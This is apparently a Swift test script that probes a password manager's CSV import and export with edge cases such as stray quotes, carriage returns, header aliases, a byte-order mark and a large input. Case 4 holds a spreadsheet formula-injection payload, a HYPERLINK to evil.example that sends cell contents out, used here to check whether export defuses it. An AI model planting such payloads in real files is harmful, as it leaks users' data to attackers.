import Foundation

func show(_ s: String) { print(s) }
func dump(_ rows: [[String]]) -> String { rows.map { "\($0)" }.joined(separator: " ; ") }

// 1. Quote in the middle of an unquoted field
let midQuote = "Title,URL,Username,Password\nsite1,https://one.example,alice,ab\"cd\nsite2,https://two.example,bob,hunter2\n"
show("mid-quote rows: \(dump(CSVParser.parse(midQuote)))")
if let r = PasswordImport.parse(csv: midQuote) {
    show("mid-quote import: credentials=\(r.credentials.map { "\($0.host)/\($0.username)/\($0.password)" }) unreadable=\(r.unreadableRows)")
} else { show("mid-quote import: nil") }

// 2. Lone CR inside an unquoted password splits the row
let loneCR = "Title,URL,Username,Password\nsite1,https://one.example,alice,pa\rss\nsite2,https://two.example,bob,hunter2\n"
if let r = PasswordImport.parse(csv: loneCR) {
    show("lone CR import: \(r.credentials.map { "\($0.host)/\($0.username)/\($0.password)" }) unreadable=\(r.unreadableRows)")
}

// 3. Round trip of a password containing quote + comma + newline (exported quoted)
let entry = PasswordEntry(host: "one.example", url: "https://one.example", username: "alice", title: "one")
var secrets = VaultSecrets()
secrets.byID[entry.id.uuidString] = PasswordSecret(password: "a\"b,c\nd", notes: "n1\r\nn2", otpAuth: nil)
let csv = PasswordExport.csv(entries: [entry], secrets: secrets)
show("export: \(csv.debugDescription)")
if let r = PasswordImport.parse(csv: csv) {
    show("round trip password: \(r.credentials.map { $0.password.debugDescription }) notes: \(r.credentials.map { $0.notes.debugDescription })")
}

// 4. Formula injection: username is not defused on export
let fEntry = PasswordEntry(host: "one.example", url: "https://one.example", username: "=HYPERLINK(\"http://evil.example/?\"&A1)", title: "t")
var fSecrets = VaultSecrets()
fSecrets.byID[fEntry.id.uuidString] = PasswordSecret(password: "p", notes: nil, otpAuth: nil)
show("export username cell: \(PasswordExport.csv(entries: [fEntry], secrets: fSecrets).split(separator: "\n")[1])")

// 5. Header fooling: a file whose header contains the alias "pass" in a non-password column
let fooled = "name,website,login,pass,notes\nexample,https://x.example,me,secret,a note\n"
if let r = PasswordImport.parse(csv: fooled) {
    show("header import: \(r.credentials.map { "\($0.host)/\($0.username)/\($0.password)/\($0.title ?? "-")" })")
}

// 6. Password with only whitespace is imported as a password
let ws = "Title,URL,Username,Password\nsite,https://ws.example,alice,   \n"
if let r = PasswordImport.parse(csv: ws) {
    show("whitespace password imported count=\(r.credentials.count) pw=\(r.credentials.map { $0.password.debugDescription })")
}

// 7. BOM before header and CRLF
let bom = "\u{FEFF}Title,URL,Username,Password\r\nsite,https://b.example,alice,pw1\r\n"
show("bom parse: \(PasswordImport.parse(csv: bom).map { $0.credentials.count } ?? -1)")

// 8. Huge input timing
var big = "Title,URL,Username,Password\n"
for i in 0..<50000 { big += "s\(i),https://h\(i).example,u\(i),p\(i)\n" }
let t0 = Date()
let bigParsed = PasswordImport.parse(csv: big)
show("50k rows: \(bigParsed?.credentials.count ?? -1) in \(String(format: "%.2f", Date().timeIntervalSince(t0))) s")
